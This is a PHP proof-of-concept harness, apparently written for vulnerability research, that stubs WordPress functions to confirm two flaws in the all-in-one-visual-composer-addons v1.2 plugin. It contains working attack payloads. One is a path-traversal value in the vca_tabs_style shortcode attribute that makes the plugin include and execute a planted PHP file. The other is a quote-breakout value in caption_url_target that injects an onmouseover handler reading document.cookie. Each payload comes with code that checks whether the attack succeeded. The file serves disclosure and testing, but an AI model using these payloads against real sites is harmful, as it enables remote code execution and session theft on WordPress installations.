<?php
// Faithful repro harness for all-in-one-visual-composer-addons v1.2
// Stubs are FAITHFUL: WPBakery passes shortcode atts to content() unvalidated at render,
// and the plugin itself calls shortcode_atts() at line 14. enqueue/plugins_url are no-ops.
function shortcode_atts($defaults, $atts, $shortcode = ''){
    $out = array();
    foreach ((array)$defaults as $k => $v) {
        $out[$k] = (is_array($atts) && array_key_exists($k, $atts)) ? $atts[$k] : $v;
    }
    return $out;
}
if (!function_exists('wp_enqueue_style'))     { function wp_enqueue_style(){}  }
if (!function_exists('wp_enqueue_script'))    { function wp_enqueue_script(){} }
if (!function_exists('plugins_url'))          { function plugins_url($p='', $f=''){ return 'http://lab/'.$p; } }
if (!function_exists('wpb_js_remove_wpautop')){ function wpb_js_remove_wpautop($c=null,$b=false){ return $c; } }
if (!function_exists('wp_get_attachment_url')){ function wp_get_attachment_url($id=0){ return ''; } }
if (!class_exists('WPBakeryShortCodesContainer')) { class WPBakeryShortCodesContainer {} }
if (!class_exists('WPBakeryShortCode'))           { class WPBakeryShortCode {} }
if (!defined('ULT_URL')) define('ULT_URL', 'http://lab/');

// Lab setup: place a marker .php on disk (represents any .php reachable on the filesystem).
file_put_contents('/var/www/html/wp-content/uploads/lfi_marker.php', '<?php echo "PWNED-LFI-EXEC-7788";');

// ===== Finding 1: LFI via vca_tabs_style (ult-tabs.php) =====
require '/var/www/html/wp-content/plugins-research/all-in-one-visual-composer-addons/includes/ult-shortcodes/ult-tabs.php';
$atts = array('vca_tabs_style' => '../../../../../../../var/www/html/wp-content/uploads/lfi_marker');
$obj = new WPBakeryShortCode_wdo_ult_tabs_parent();
$m = new ReflectionMethod('WPBakeryShortCode_wdo_ult_tabs_parent', 'content');
$m->setAccessible(true);
$out = $m->invoke($obj, $atts, '[wdo_ult_tabs_child vca_tab_title="a"]x[/wdo_ult_tabs_child]');
echo "\n=== RT-LFI-RESULT ===\n";
echo (strpos($out, 'PWNED-LFI-EXEC-7788') !== false) ? "CONFIRMED: attribute -> include() executed planted .php\n" : "NOT-CONFIRMED\n";
echo "include_path = /tabs-templates/" . $atts['vca_tabs_style'] . ".php\n";

// ===== Finding 2: Stored XSS via caption_url_target (ult-image-caption.php) =====
require '/var/www/html/wp-content/plugins-research/all-in-one-visual-composer-addons/includes/ult-shortcodes/ult-image-caption.php';
$xatts = array('caption_url_target' => '" onmouseover="alert(document.cookie)', 'caption_style' => 'circle', 'hover_effect' => 'effect1');
$xo = new WPBakeryShortCode_wdo_ult_image_caption_hover();
$xm = new ReflectionMethod('WPBakeryShortCode_wdo_ult_image_caption_hover', 'content');
$xm->setAccessible(true);
$xout = $xm->invoke($xo, $xatts, 'body');
echo "\n=== RT-XSS-RESULT ===\n";
echo (strpos($xout, 'onmouseover="alert(document.cookie)') !== false) ? "CONFIRMED: attribute broke out of quoted context (unescaped echo)\n" : "NOT-CONFIRMED\n";
$p = strpos($xout, 'taphover');
echo "snippet: " . trim(substr($xout, $p !== false ? $p : 0, 140)) . "\n";
